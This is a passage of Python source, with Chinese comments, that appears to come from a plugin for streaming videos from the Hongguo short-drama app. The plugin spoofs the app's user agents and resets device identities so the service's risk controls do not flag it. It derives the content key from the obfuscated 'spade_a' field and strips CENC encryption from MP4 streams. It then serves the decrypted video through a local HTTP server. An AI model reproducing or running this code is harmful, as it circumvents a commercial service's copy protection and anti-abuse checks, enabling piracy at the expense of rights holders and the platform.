        with open(path, "w", encoding="utf-8") as handle:
            handle.write(host)
    except Exception:
        pass


def _hg_host_discover() -> list:
    """从官网首页 HTML 里抠取流域名线索(默认 6 小时缓存一次, 失败返回空表)。"""
    global _VIDEO_HOST_DISCOVER
    with _VIDEO_HOST_LOCK:
        cached = _VIDEO_HOST_DISCOVER
    if cached and time.time() - cached[0] < VIDEO_HOST_TTL:
        return cached[1]
    found = []
    try:
        resp = requests.get(SITE + "/", timeout=VIDEO_HOST_TIMEOUT,
                            headers={"User-Agent": UA})
        seen = set()
        for host in re.findall(r"([a-z0-9][a-z0-9\-\.]*\.fqnovel\.com)",
                               resp.text or ""):
            host = host.strip().lower()
            if host and host not in seen:
                seen.add(host)
                found.append(host)
    except Exception:
        found = []
    with _VIDEO_HOST_LOCK:
        _VIDEO_HOST_DISCOVER = (time.time(), found)
    return found


def _hg_host_alive(host: str) -> bool:
    """DNS 预筛: 解析不出来的域名直接跳过, 省掉一次必然失败的签名请求。"""
    with _VIDEO_HOST_LOCK:
        if host in _VIDEO_HOST_DEAD:
            return False
    try:
        socket.gethostbyname(host)
        return True
    except Exception:
        with _VIDEO_HOST_LOCK:
            _VIDEO_HOST_DEAD.add(host)
        return False


def _hg_video_hosts() -> list:
    """候选顺序: 会话内可用 -> 上次成功(持久化) -> 官网线索 -> 内置候选; 去重并跳过 DNS 死域名。"""
    with _VIDEO_HOST_LOCK:
        good = _VIDEO_HOST_GOOD
    order = []
    for host in ([good, _hg_host_last_good()] + _hg_host_discover()
                 + list(VIDEO_HOST_CANDIDATES)):
        host = str(host or "").strip().lower()
        if host and host not in order:
            order.append(host)
    alive = [host for host in order if _hg_host_alive(host)]
    return alive or order


def _hg_host_mark(host: str, ok: bool) -> None:
    """标记域名可用性: 可用就记住并持久化, 失败则从会话缓存里清掉。"""
    global _VIDEO_HOST_GOOD
    with _VIDEO_HOST_LOCK:
        if ok:
            _VIDEO_HOST_GOOD = host
        elif _VIDEO_HOST_GOOD == host:
            _VIDEO_HOST_GOOD = ""
    if ok:
        _hg_host_save(host)


UA = "Mozilla/5.0 (Linux; Android 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
APP_UA = "com.phoenix.read/74232 (Linux; U; Android 16; zh_CN; 25053RT47C; Build/BP2A.250605.031.A3; Cronet/TTNetVersion:04657795 2026-01-23 QuicVersion:c67e9834 2025-09-08)"
MEDIA_UA = "com.phoenix.read/74232"
# 海阔签名链路(注册 + 取流)统一用 7.1.3.32, 与 _video_model 里 hiker 参数版本号一致,
# 避免同一个设备「注册 7.1.3.32 / 播放 7.4.2.32」被风控当成异常。
_HIKER_UA = "com.phoenix.read/71332 (Linux; U; Android 16; zh_CN; 25053RT47C; Build/BP2A.250605.031.A3; Cronet/TTNetVersion:04657795 2026-01-23 QuicVersion:c67e9834 2025-09-08)"




_HTML_FETCH_ATTEMPTS = 3

_HTML_FETCH_BACKOFF_SECONDS = 1.5

_RANGE_FETCH_ATTEMPTS = 3

_RANGE_FETCH_BACKOFF_SECONDS = 0.8

class HongguoPluginError(RuntimeError):
    pass

def _text(value: Any) -> str:
    return str(value or "").strip()

def _first(*values: Any) -> str:
    for value in values:
        if isinstance(value, (list, tuple)):
            result = _first(*value)
        elif isinstance(value, Mapping):
            result = _first(
                value.get("url"),
                value.get("uri"),
                value.get("src"),
                value.get("download_url"),
                value.get("main_url"),
                value.get("backup_url"),
                value.get("backup_url_1"),
                value.get("play_addr"),
                value.get("url_list"),
            )
        else:
            result = _text(value)
        if result:
            return result
    return ""

def _json_response(response: requests.Response) -> Any:
    response.raise_for_status()
    try:
        return response.json()
    except ValueError as exc:
        raise HongguoPluginError("上游响应不是 JSON") from exc

def _get_html(url: str, *, attempts: int = _HTML_FETCH_ATTEMPTS) -> str:
    last_error: Exception | None = None
    for attempt in range(max(1, attempts)):
        try:
            response = requests.get(
                url,
                headers={
                    "User-Agent": UA,
                    "Accept-Language": "zh-CN,zh;q=0.9",
                },
                timeout=30,
            )
            response.raise_for_status()
            response.encoding = response.encoding or "utf-8"
            return response.text
        except Exception as error:  # transient proxy/DNS/read failures
            last_error = error
            if attempt + 1 < max(1, attempts):
                time.sleep(_HTML_FETCH_BACKOFF_SECONDS * (attempt + 1))
    raise HongguoPluginError(f"fetch failed: {url}") from last_error

def _router_data(html: str) -> dict[str, Any]:
    match = re.search(r"(?:window\.)?_ROUTER_DATA\s*=\s*", html)
    if not match:
        raise HongguoPluginError("页面没有路由数据")
    try:
        value, _ = json.JSONDecoder().raw_decode(html[match.end() :])
    except json.JSONDecodeError as exc:
        raise HongguoPluginError("页面路由数据解析失败") from exc
    if not isinstance(value, dict):
        raise HongguoPluginError("页面路由数据格式错误")
    return value

def _media_url(item: Mapping[str, Any]) -> str:
    return _first(
        item.get("main_url"),
        item.get("backup_url"),
        item.get("backup_url_1"),
        item.get("play_addr"),
        item.get("url"),
    )

def _spade_value(item: Mapping[str, Any]) -> str:
    encrypt_info = item.get("encrypt_info")
    if not isinstance(encrypt_info, Mapping):
        encrypt_info = {}
    return _first(item.get("spade_a"), encrypt_info.get("spade_a"))

def derive_content_key(spade_b64: str) -> bytes:
    raw = _b64(spade_b64)
    if len(raw) < 3:
        raise HongguoPluginError("spade_a 太短")
    v8 = len(raw) - (raw[0] ^ raw[1] ^ raw[2]) + 47
    if v8 <= 0 or 1 + v8 > len(raw):
        v8 = len(raw) - 1
    if v8 < 33:
        raise HongguoPluginError("spade_a 长度异常")
    value = bytearray(raw[1 : 1 + v8])
    va, vb = 85, 246
    for index in range(v8):
        previous = va if index & 1 else vb
        if index & 1:
            va = value[index]
        else:
            vb = value[index]
        value[index] = (-21 - bin(index).count("1") + (previous ^ value[index])) & 0xFF
    try:
        return binascii.unhexlify(bytes(value[1:33]).decode("ascii"))
    except (ValueError, binascii.Error) as exc:
        raise HongguoPluginError("spade_a 密钥材料无效") from exc

def _find_box(data: memoryview, fourcc: bytes, start: int) -> tuple[int, int]:
    for index in range(max(4, start), len(data) - 4):
        if data[index : index + 4] != fourcc:
            continue
        size = struct.unpack(">I", data[index - 4 : index])[0]
        if size == 1 and index + 12 <= len(data):
            size = struct.unpack(">Q", data[index + 4 : index + 12])[0]
        if 8 <= size <= 5_000_000 and index - 4 + size <= len(data):
            return index - 4, size
    return -1, 0

def _box_body(data: memoryview, fourcc: bytes, start: int) -> memoryview | None:
    offset, size = _find_box(data, fourcc, start)
    return data[offset + 8 : offset + size] if offset >= 0 else None

def _parse_track(
    moov: memoryview,
    track_offset: int,
) -> tuple[list[int], list[int], list[int], list[int], int, int] | None:
    if track_offset < 0:
        return None
    stbl_offset, _ = _find_box(moov, b"stbl", track_offset + 8)
    if stbl_offset < 0:
        return None
    stsz = _box_body(moov, b"stsz", stbl_offset)
    stco = _box_body(moov, b"stco", stbl_offset)
    co64 = _box_body(moov, b"co64", stbl_offset)
    stsc = _box_body(moov, b"stsc", stbl_offset)
    saiz = _box_body(moov, b"saiz", stbl_offset)
    saio = _box_body(moov, b"saio", stbl_offset)
    if any(value is None for value in (stsz, stsc, saiz, saio)) or (
        stco is None and co64 is None
    ):
        return None
    assert stsz is not None and stsc is not None
    assert saiz is not None and saio is not None
    default_size = struct.unpack(">I", stsz[4:8])[0]
    sample_count = struct.unpack(">I", stsz[8:12])[0]
    sizes = (
        [default_size] * sample_count
        if default_size
        else [
            struct.unpack(">I", stsz[12 + index * 4 : 16 + index * 4])[0]
            for index in range(sample_count)
        ]
    )
    chunk_table = stco if stco is not None else co64
    assert chunk_table is not None
    chunk_count = struct.unpack(">I", chunk_table[4:8])[0]
    chunk_width = 4 if stco is not None else 8
    offsets = [
        int.from_bytes(
            chunk_table[
                8 + index * chunk_width : 8 + (index + 1) * chunk_width
            ],
            "big",
        )
        for index in range(chunk_count)
    ]
    entry_count = struct.unpack(">I", stsc[4:8])[0]
    entries = [
        (
            struct.unpack(">I", stsc[8 + index * 12 : 12 + index * 12])[0],
            struct.unpack(">I", stsc[12 + index * 12 : 16 + index * 12])[0],
        )
        for index in range(entry_count)
    ]
    chunk_samples = [0] * chunk_count
    for index, (first_chunk, samples_per_chunk) in enumerate(entries):
        end = entries[index + 1][0] - 1 if index + 1 < len(entries) else chunk_count
        for chunk in range(first_chunk - 1, min(end, chunk_count)):
            chunk_samples[chunk] = samples_per_chunk
    saiz_flags = int.from_bytes(saiz[1:4], "big")
    saiz_cursor = 12 if saiz_flags & 1 else 4
    if len(saiz) < saiz_cursor + 5:
        return None
    default_aux_size = saiz[saiz_cursor]
    aux_count = struct.unpack(">I", saiz[saiz_cursor + 1 : saiz_cursor + 5])[0]
    aux_sizes = (
        [default_aux_size] * aux_count
        if default_aux_size
        else [
            int(saiz[saiz_cursor + 5 + index])
            for index in range(aux_count)
            if saiz_cursor + 5 + index < len(saiz)
        ]
    )
    if len(aux_sizes) != aux_count:
        return None
    saio_flags = int.from_bytes(saio[1:4], "big")
    saio_cursor = 12 if saio_flags & 1 else 4
    offset_width = 8 if saio[0] == 1 else 4
    if len(saio) < saio_cursor + 4 + offset_width:
        return None
    entry_count = int.from_bytes(saio[saio_cursor : saio_cursor + 4], "big")
    if entry_count < 1:
        return None
    aux_offset = int.from_bytes(
        saio[saio_cursor + 4 : saio_cursor + 4 + offset_width],
        "big",
    )
    return sizes, offsets, chunk_samples, aux_sizes, aux_offset, sample_count

def _replace_fourcc(data: bytearray, old: bytes, new: bytes) -> None:
    position = 0
    while True:
        position = data.find(old, position)
        if position < 0:
            return
        data[position : position + len(old)] = new
        position += len(new)

def _replace_sinf(data: bytearray) -> None:
    position = 0
    while True:
        position = data.find(b"sinf", position)
        if position < 0:
            return
        if position >= 4:
            size = struct.unpack(">I", data[position - 4 : position])[0]
            end = position - 4 + size
            if 8 <= size < 50_000 and end <= len(data):
                data[position : position + 4] = b"free"
                data[position + 4 : end] = b"\x00" * max(0, end - position - 4)
                position = end
                continue
        position += 4

def decrypt_mp4_cenc(data: bytes, content_key: bytes) -> bytes:
    if len(content_key) != 16:
        raise HongguoPluginError("CENC 密钥长度错误")
    result = bytearray(data)
    if len(result) < 16:
        raise HongguoPluginError("MP4 数据过短")
    moov_start, moov_size = _find_box(memoryview(result), b"moov", 0)
    if moov_start < 0 or moov_size < 8:
        raise HongguoPluginError("MP4 moov 越界")
    moov = memoryview(result)[moov_start : moov_start + moov_size]
    tracks: list[int] = []
    track_search = 0
    while True:
        track, track_size = _find_box(moov, b"trak", track_search)
        if track < 0:
            break
        tracks.append(track)
        track_search = track + max(track_size, 8)
    decrypted_samples = 0
    for track in tracks:
        parsed = _parse_track(moov, track)
        if parsed is None:
            continue
        sizes, offsets, chunk_counts, aux_sizes, aux_offset, sample_count = parsed
        aux_size = sum(max(size, 8) for size in aux_sizes)
        if not sample_count or aux_offset < 0 or aux_offset + aux_size > len(result):
            continue
        aux = result[aux_offset : aux_offset + aux_size]
        sample_index = 0
        aux_index = 0
        for chunk_index, chunk_offset in enumerate(offsets):
            current = chunk_offset
            for _ in range(chunk_counts[chunk_index]):
                if sample_index >= sample_count or sample_index >= len(sizes):
                    break
                size = sizes[sample_index]
                if current + size > len(result):
                    raise HongguoPluginError("MP4 样本越界")
                if sample_index >= len(aux_sizes):
                    raise HongguoPluginError("MP4 辅助信息数量不足")
                entry_size = max(aux_sizes[sample_index], 8)
                iv = bytes(aux[aux_index : aux_index + min(entry_size, 8)]).ljust(
                    8, b"\0"
                ) + b"\0" * 8
                result[current : current + size] = _aes_ctr_decrypt(
                    content_key, iv, bytes(result[current : current + size])
                )
                current += size
                sample_index += 1
                aux_index += entry_size
                decrypted_samples += 1
    if not decrypted_samples:
        raise HongguoPluginError("MP4 没有可解密的 CENC 样本")
    moov_buffer = bytearray(result[moov_start : moov_start + moov_size])
    _restore_cenc_codecs(moov_buffer)
    _replace_sinf(moov_buffer)
    result[moov_start : moov_start + moov_size] = moov_buffer
    return bytes(result)

# 媒体 CDN 不带 Referer: 部分边缘节点(v5-bd-daily-reading-video)带 Referer 必回 403,
# 去掉后同地址立刻 206 —— 这正是"某一集加载失败、再点一下又能播"的根因。
MEDIA_HEADERS = {"User-Agent": MEDIA_UA}

_STREAM_PORT_RANGE = (9990, 10000)
# 播放链路开关：True = 有原生 AES 时优先本机 Range 流（首帧快，不撞播放器超时）。
# 万一某个壳不接受 127.0.0.1 直链，把这里改成 False 即可退回壳代理(localProxy)老路径。
PREFER_LOCAL_STREAM = True
_STREAM_CHUNK = 1 << 20
_STREAM_HEAD_PROBE = 1 << 16
_STREAM_TTL_SECONDS = 900
_STREAM_MAX_SESSIONS = 4
_STREAM_STATE: dict[str, Any] = {"port": 0, "server": None, "sessions": {}}
_STREAM_LOCK = threading.RLock()
_STREAM_BUILD_LOCKS: dict[str, threading.Lock] = {}
_STREAM_BUILD_GUARD = threading.RLock()


def _stream_build_lock(cache_key: str) -> threading.Lock:
    with _STREAM_BUILD_GUARD:
        lock = _STREAM_BUILD_LOCKS.get(cache_key)
        if lock is None:
            lock = _STREAM_BUILD_LOCKS[cache_key] = threading.Lock()
        return lock


def _toplevel_boxes(buf: bytes) -> list[tuple[int, int, bytes]]:
    boxes: list[tuple[int, int, bytes]] = []
    cursor = 0
    while cursor + 8 <= len(buf):
        size = struct.unpack(">I", buf[cursor : cursor + 4])[0]
        fourcc = bytes(buf[cursor + 4 : cursor + 8])
        if size == 1:
            if cursor + 16 > len(buf):
                break
            size = struct.unpack(">Q", buf[cursor + 8 : cursor + 16])[0]
        if size < 8:
            break
        boxes.append((cursor, size, fourcc))
        cursor += size
    return boxes


def _range_get(url: str, start: int, end: int, deadline: float | None = None) -> tuple[bytes, int]:
    headers = dict(MEDIA_HEADERS)
    headers["Range"] = "bytes=%d-%d" % (start, end)
    expected = end - start + 1
    last_error: Exception | None = None
    for attempt in range(_RANGE_FETCH_ATTEMPTS):
        timeout = 16.0
        if deadline is not None:
            # 建会话阶段带整体限时: 坏集/CDN 卡住时按剩余预算快速失败, 不把播放器拖到超时。
            remaining = deadline - time.time()
            if remaining <= 0:
                raise last_error or HongguoPluginError("媒体分片请求超时")
            timeout = min(timeout, max(2.0, remaining))
        if attempt:
            time.sleep(_RANGE_FETCH_BACKOFF_SECONDS * attempt)
        try:
            # 单次分片 16s 足够: 超时过长会让播放器先超时, 表现为"这一集加载失败"。
            response = requests.get(url, headers=headers, timeout=timeout)
        except requests.RequestException as error:
            last_error = error
            continue
        if response.status_code not in (200, 206):
            last_error = HongguoPluginError(
                "媒体分片请求失败 %s" % response.status_code
            )
            continue
        body = response.content
        # 上游偶发返回短包；短于请求长度时重试，避免播放器收到截断数据。
        if not body or (response.status_code == 206 and len(body) < expected):
            last_error = HongguoPluginError(
                "媒体分片长度不足 %d/%d" % (len(body), expected)
            )
            continue
        total = 0
        content_range = response.headers.get("Content-Range") or ""
        if "/" in content_range:
            tail = content_range.rsplit("/", 1)[1].strip()
            if tail.isdigit():
                total = int(tail)
        if not total:
            length = response.headers.get("Content-Length") or ""
            total = int(length) if length.isdigit() else 0
        return body, total
    raise last_error or HongguoPluginError("媒体分片请求失败")


_WEB_MP4_BASE = "https://hongguoduanju.com/video/public"
# App 取流口失效后, 这段时间内直接走官网直链(到期再探一次, 上游恢复会自动切回高清)。
_WEB_DIRECT_UNTIL = 0.0


def _hg_web_mp4_url(video_id: str, deadline: float | None = None) -> str:
    """官方网页版兜底直链(明文 360p MP4, 无需签名, 也不需要 CENC 解密)。

    2026-11-17 起 App 取流口 /novel/player/multi_video_model 整条下线:
    换域名、补签名、带 x-medusa 都只回 200 空包; 官网 player 页这一层
    (video/public/<vid>/360p.mp4) 仍可直连, 作为最后一层兜底。
    """
    if not str(video_id).isdigit():
        return ""
    url = "%s/%s/360p.mp4" % (_WEB_MP4_BASE, video_id)
    timeout = 8.0
    if deadline is not None:
        remaining = deadline - time.time()
        if remaining <= 0:
            return ""
        timeout = min(timeout, max(2.0, remaining))
    try:
        probe = requests.get(
            url,
            headers={"User-Agent": MEDIA_UA, "Range": "bytes=0-0"},
            timeout=timeout,
        )
    except requests.RequestException:
        return ""
    if probe.status_code in (200, 206) and probe.content:
        return url
    return ""


def _hg_web_model(video_id: str, deadline: float | None = None) -> dict[str, Any] | None:
    """把官网直链包装成和 App 取流口一致的模型结构, 后续建会话流程不用改。"""
    web_url = _hg_web_mp4_url(video_id, deadline)
    if not web_url:
        return None
    return {"video_list": [{"main_url": web_url, "definition": "360p"}]}


def _fetch_moov(url: str, deadline: float | None = None) -> tuple[int, int, bytes]:
    probe, total = _range_get(url, 0, _STREAM_HEAD_PROBE - 1, deadline=deadline)
    if not total:
        raise HongguoPluginError("媒体总长度未知")
    moov_start = 0
    moov_size = 0
    for offset, size, fourcc in _toplevel_boxes(probe):
        if fourcc == b"moov":
            moov_start = offset
            moov_size = size
            break
    if not moov_size:
        raise HongguoPluginError("未找到 moov 顶层盒")
    if moov_start + moov_size > total:
        raise HongguoPluginError("moov 越界")
    if moov_start + moov_size <= len(probe):
        return total, moov_start, bytes(probe[moov_start : moov_start + moov_size])
    moov, _ = _range_get(url, moov_start, moov_start + moov_size - 1, deadline=deadline)
    if len(moov) != moov_size:
        raise HongguoPluginError("moov 分片长度不符")
    return total, moov_start, moov


def _original_format_near(data: bytearray, entry_pos: int, default: bytes) -> bytes:
    """从 sample entry 后的 sinf/frma 读取原始四字符码（avc1/hvc1/mp4a 等）。"""
    blob = bytes(data[entry_pos : min(len(data), entry_pos + 800)])
    idx = 0
    while True:
        pos = blob.find(b"frma", idx)
        if pos < 0:
            return default
        if pos + 8 <= len(blob):
            fmt = bytes(blob[pos + 4 : pos + 8])
            if fmt not in (b"", b"\x00\x00\x00\x00", b"encv", b"enca") and all(32 <= c < 127 for c in fmt):
                return fmt
        idx = pos + 4


def _restore_cenc_codecs(data: bytearray) -> None:
    """把 encv/enca 还原为 frma 中的真实编码，避免一律改成 hvc1 导致只有声音。"""
    pos = 0
    while True:
        pos = data.find(b"encv", pos)
        if pos < 0:
            break
        data[pos : pos + 4] = _original_format_near(data, pos, b"avc1")
        pos += 4
    pos = 0
    while True:
        pos = data.find(b"enca", pos)
        if pos < 0:
            break
        data[pos : pos + 4] = _original_format_near(data, pos, b"mp4a")
        pos += 4


def _rewrite_moov(moov: bytes) -> bytes:
    result = bytearray(moov)
    _restore_cenc_codecs(result)
    _replace_sinf(result)
    return bytes(result)


# 红果非 1080 线路部分集数用 bvc2(ByteVC2) 私有编码，ExoPlayer/ijk 解不了，
# 播放器直接报 "Failed to initialize a decoder for codec"。
# 只认这些标准视频编码；探测到 bvc2 就回退到其它可解码清晰度。
_PLAYABLE_VIDEO_CODECS = {b"avc1", b"avc3", b"hvc1", b"hev1", b"av01", b"vp09", b"mp4v"}
_AUDIO_SAMPLE_CODECS = {b"mp4a", b"ac-3", b"ec-3", b"opus", b"alac", b"samr", b"dtsc", b"flac"}


def _moov_video_codecs(moov: bytes) -> set[bytes]:
    """收集 moov 里各视频轨 stsd 的真实四字符码（encv 沿 frma 还原）。"""
    data = bytes(moov)
    codecs: set[bytes] = set()
    search = 0
    while True:
        pos = data.find(b"stsd", search)
        if pos < 4:
            break
        search = pos + 4
        box_size = struct.unpack(">I", data[pos - 4 : pos])[0]
        if box_size < 16 or pos - 4 + box_size > len(data):
            continue
        box_end = pos - 4 + box_size
        count = struct.unpack(">I", data[pos + 8 : pos + 12])[0]
        entry = pos + 12
        for _ in range(count):
            if entry + 8 > box_end:
                break
            entry_size = struct.unpack(">I", data[entry : entry + 4])[0]
            if entry_size < 8 or entry + entry_size > box_end:
                break
            fourcc = data[entry + 4 : entry + 8]
            if fourcc in (b"encv", b"enca"):
                fourcc = _original_format_near(
                    bytearray(data[entry : entry + entry_size]), 4, b""
                )
            if fourcc and fourcc not in _AUDIO_SAMPLE_CODECS:
                codecs.add(fourcc)
            entry += entry_size
    return codecs


def _moov_playable(moov: bytes) -> bool:
    codecs = _moov_video_codecs(moov)
    return bool(codecs) and all(codec in _PLAYABLE_VIDEO_CODECS for codec in codecs)


def _mp4_playable(data: bytes) -> bool:
    """整集文件是否能被标准播放器解码（moov 必须是 faststart 在文件前部）。"""
    if not data or len(data) < 64:
        return False
    for offset, size, fourcc in _toplevel_boxes(data):
        if fourcc == b"moov":
            return _moov_playable(data[offset : offset + size])
    return False


def _sample_table(moov: bytes, moov_start: int) -> list[tuple[int, int, bytes]]:
    view = memoryview(moov)
    samples: list[tuple[int, int, bytes]] = []
    track_search = 0
    while True:
        track, track_size = _find_box(view, b"trak", track_search)
        if track < 0:
            break
        track_search = track + max(track_size, 8)
        parsed = _parse_track(view, track)
        if parsed is None:
            continue
        sizes, offsets, chunk_counts, aux_sizes, aux_offset, sample_count = parsed
        aux_length = sum(max(size, 8) for size in aux_sizes)
        aux_local = aux_offset - moov_start
        if aux_local < 0 or aux_local + aux_length > len(moov):
            raise HongguoPluginError("CENC 辅助信息不在 moov 内，无法流式解密")
        aux = moov[aux_local : aux_local + aux_length]
        sample_index = 0
        aux_index = 0
        for chunk_index, chunk_offset in enumerate(offsets):
            current = chunk_offset
            for _ in range(chunk_counts[chunk_index]):
                if sample_index >= sample_count or sample_index >= len(sizes):
                    break
                if sample_index >= len(aux_sizes):
                    raise HongguoPluginError("CENC 辅助信息数量不足")
                entry_size = max(aux_sizes[sample_index], 8)
                initial_vector = bytes(
                    aux[aux_index : aux_index + min(entry_size, 8)]
                ).ljust(8, b"\0") + b"\0" * 8
                samples.append((current, sizes[sample_index], initial_vector))
                current += sizes[sample_index]
                aux_index += entry_size
                sample_index += 1
    if not samples:
        raise HongguoPluginError("moov 中没有可解密的 CENC 样本")
    samples.sort()
    return samples


class _StreamSession:
    """按 Range 逐块拉取加密 MP4，边下边解 CENC，供本地播放器直连。"""

    def __init__(
        self,
        url: str,
        content_key: bytes,
        total: int,
        moov_start: int,
        moov: bytes,
        encrypted: bool = True,
    ) -> None:
        if encrypted and len(content_key) != 16:
            raise HongguoPluginError("CENC 密钥长度错误")
        self.url = url
        # 备用接口给的 bytevc1 线路本身未加密, 直接透传, 不能再按 CENC 去解。
        self.encrypted = encrypted
        self.content_key = content_key
        self.total = total
        self.moov_start = moov_start
        self.moov_plain = _rewrite_moov(moov)
        self.moov_end = moov_start + len(moov)
        # 未加密线路没有 senc 样本表, 不能走 CENC 解析, 否则会直接报错。
        self.samples = _sample_table(moov, moov_start) if encrypted else []
        self.offsets = [item[0] for item in self.samples]
        self.created = time.time()

    def expired(self) -> bool:
        return time.time() - self.created > _STREAM_TTL_SECONDS

    def _patch(self, buffer: bytearray, base: int) -> None:
        end = base + len(buffer) - 1
        index = max(bisect.bisect_right(self.offsets, base) - 1, 0)
        while self.encrypted and index < len(self.samples):
            offset, size, initial_vector = self.samples[index]
            index += 1
            if offset > end:
                break
            if offset + size <= base:
                continue
            first = max(offset, base)
            last = min(offset + size - 1, end)
            skip = first - offset
            counter = (
                (int.from_bytes(initial_vector, "big") + skip // 16)
                & ((1 << 128) - 1)
            ).to_bytes(16, "big")
            padding = skip % 16
            plain = _aes_ctr_decrypt(
                self.content_key,
                counter,
                b"\0" * padding + bytes(buffer[first - base : last - base + 1]),
            )
            buffer[first - base : last - base + 1] = plain[padding:]
        if base < self.moov_end and end >= self.moov_start:
            first = max(base, self.moov_start)
            last = min(end, self.moov_end - 1)
            buffer[first - base : last - base + 1] = self.moov_plain[
                first - self.moov_start : last - self.moov_start + 1
            ]

    def read_range(self, start: int, end: int) -> bytes:
        raw, _ = _range_get(self.url, start, end)
        if not raw:
            raise HongguoPluginError("媒体分片为空")
        buffer = bytearray(raw)
        self._patch(buffer, start)
        return bytes(buffer)

    def iter_range(self, start: int, end: int):
        cursor = start
        while cursor <= end:
            stop = min(cursor + _STREAM_CHUNK - 1, end)
            block = self.read_range(cursor, stop)
            yield block
            cursor += len(block)


def _stream_session_build(video_id: str, config: Mapping[str, Any], quality: str = "1080") -> "_StreamSession":
    quality = quality if quality in _QUALITY_LINE_NAME_TO_Q else "1080"
    cache_key = "%s|%s" % (video_id, quality)
    with _STREAM_LOCK:
        sessions = _STREAM_STATE["sessions"]
        for key in [key for key, item in sessions.items() if item.expired()]:
            sessions.pop(key, None)
        session = sessions.get(cache_key)
    if session is not None:
        return session
    total = moov_start = 0
    moov = b""
    spade = ""
    url = ""
    last_err: Exception | None = None
    # 整体建会话限时: 坏集/风控时不能无限重试, 否则播放器的重试请求会一起被锁住空等
    deadline = time.time() + 14.0
    built = False
    # 请求的清晰度优先；该集若用 bvc2 私有编码，播放器解不了，回退到 1080 等可解码线路。
    order = [quality] + [item for item in ("1080", "720", "540", "480", "360") if item != quality]
    for wanted in order:
        if time.time() > deadline:
            break
        # 建会话要打取流签名接口，偶发风控/域名抖动时自动换凭证再来一轮，
        # 避免播放器第一次 Range 请求就吃到 502 然后报"加载错误"。
        for attempt in range(2):
            if time.time() > deadline:
                break
            cfg = config
            if attempt:
                try:
                    auto = _hg_device_reset()
                    cfg = {_DID_KEY: auto[_DID_KEY], "install_id": auto["install_id"]}
                except Exception:
                    pass
            try:
                model = _video_model(video_id, cfg, deadline=deadline)
                _, item = _select_quality(_video_list_from_model(model), wanted)
                url = _media_url(item)
                spade = _spade_value(item)
                if not url:
                    raise HongguoPluginError("播放模型缺少地址")
                key_seed = _key_seed_from_model(model)
                if key_seed:
                    try:
                        url = _decrypt_spade_url(url, key_seed)
                    except HongguoPluginError:
                        pass
                total, moov_start, moov = _fetch_moov(url, deadline=deadline)
                built = True
                break
            except Exception as err:
                last_err = err
        if not built:
            continue
        if not _moov_playable(moov):
            last_err = HongguoPluginError(
                "%s 线路视频编码不支持: %s"
                % (wanted, b",".join(sorted(_moov_video_codecs(moov))))
            )
            built = False
            continue
        break
    if not built:
        raise HongguoPluginError("播放会话创建失败: %s" % last_err)
    encrypted = b"encv" in moov or b"enca" in moov
    if encrypted and not spade:
        raise HongguoPluginError("加密线路缺少密钥材料")
    session = _StreamSession(
        url,
        derive_content_key(spade) if encrypted else b"\0" * 16,
        total,
        moov_start,
        moov,
        encrypted=encrypted,
    )
    with _STREAM_LOCK:
        sessions = _STREAM_STATE["sessions"]
        while len(sessions) >= _STREAM_MAX_SESSIONS:
            sessions.pop(next(iter(sessions)), None)
        sessions[cache_key] = session
    return session


def _stream_session(video_id: str, config: Mapping[str, Any], quality: str = "1080") -> "_StreamSession":
    """会话入口: 同一集串行建会话(单飞), 预取线程和播放器请求不会重复签名/拉 moov。"""
    quality = quality if quality in _QUALITY_LINE_NAME_TO_Q else "1080"
    cache_key = "%s|%s" % (video_id, quality)
    with _STREAM_LOCK:
        session = _STREAM_STATE["sessions"].get(cache_key)
    if session is not None and not session.expired():
        return session
    lock = _stream_build_lock(cache_key)
    # 预取线程若卡住(坏集/风控), 播放器请求不能陪它等到超时: 最多等 6s 就自己建
    # (健康网络下建会话只要 1~2s, 只有异常情况才会走到这里, 顶多多签一次取流)。
    if not lock.acquire(timeout=6.0):
        return _stream_session_build(video_id, config, quality)
    try:
        # 等锁期间可能已被预取线程建好, 双检一次直接复用
        with _STREAM_LOCK:
            session = _STREAM_STATE["sessions"].get(cache_key)
        if session is not None and not session.expired():
            return session
        return _stream_session_build(video_id, config, quality)
    finally:
        lock.release()


def _prefetch_stream(video_id: str, quality: str, config: Mapping[str, Any]) -> None:
    """拿到播放地址时就在后台把会话建好(签名取流 + moov), 首条 Range 请求直接出画面。

    之前会话是播放器发首条 Range 时才建, 取流域名抖动/慢一轮就会超过播放器超时,
    表现为"某集加载失败, 再点一下又能播"; 预取+单飞把这段耗时挪到播放器等待之前。
    """
    def run() -> None:
        try:
            _stream_session(video_id, config, quality)
        except Exception:
            pass
    try:
        threading.Thread(target=run, daemon=True).start()
    except Exception:
        pass


_RANGE_UNSATISFIABLE = "unsatisfiable"

def _parse_range(value: str, total: int) -> Any:
    """解析 Range 头。返回 (start, end)、None（忽略）或 _RANGE_UNSATISFIABLE。"""
    text = (value or "").strip().lower()
    if not text.startswith("bytes="):
        return None
    spec = text[6:].split(",")[0].strip()
    if "-" not in spec:
        return None
    left, right = spec.split("-", 1)
    if not left:
        if not right.isdigit():
            return None
        length = min(int(right), total)
        if not length:
            return _RANGE_UNSATISFIABLE
        return total - length, total - 1
    if not left.isdigit():
        return None
    start = int(left)
    end = int(right) if right.isdigit() else total - 1
    end = min(end, total - 1)
    if start >= total or start > end:
        return _RANGE_UNSATISFIABLE
    return start, end


class _StreamHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "hg-stream"

    def log_message(self, *args: Any) -> None:
        return None

    def _params(self) -> dict[str, str]:
        parsed = urlparse(self.path)
        query = parse_qs(parsed.query)
        video_id = (query.get("vid") or query.get("id") or [""])[0]
        if not video_id:
            video_id = parsed.path.rsplit("/", 1)[-1].split(".")[0]
        return {
            "vid": video_id if video_id.isdigit() else "",
            "quality": (query.get("q") or ["1080"])[0],
            _DID_KEY: (query.get("did") or [""])[0],
            "install_id": (query.get("iid") or [""])[0],
        }

    def _fail(self, code: int, message: bytes) -> None:
        self.send_response(code)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(message)))
        self.send_header("Connection", "close")
        self.end_headers()
        try:
            self.wfile.write(message)
        except OSError:
            pass

    def do_HEAD(self) -> None:  # noqa: N802 - 标准库回调命名
        self._serve(body=False)

    def do_GET(self) -> None:  # noqa: N802 - 标准库回调命名
        self._serve(body=True)

    def _serve(self, body: bool) -> None:
        route = urlparse(self.path).path
        if not route.endswith(".mp4"):
            self._fail(404, b"not found")
            return
        params = self._params()
        if not params["vid"]:
            self._fail(400, b"missing vid")
            return
        try:
            session = None
            started = time.time()
            for build_attempt in range(2):
                try:
                    session = _stream_session(
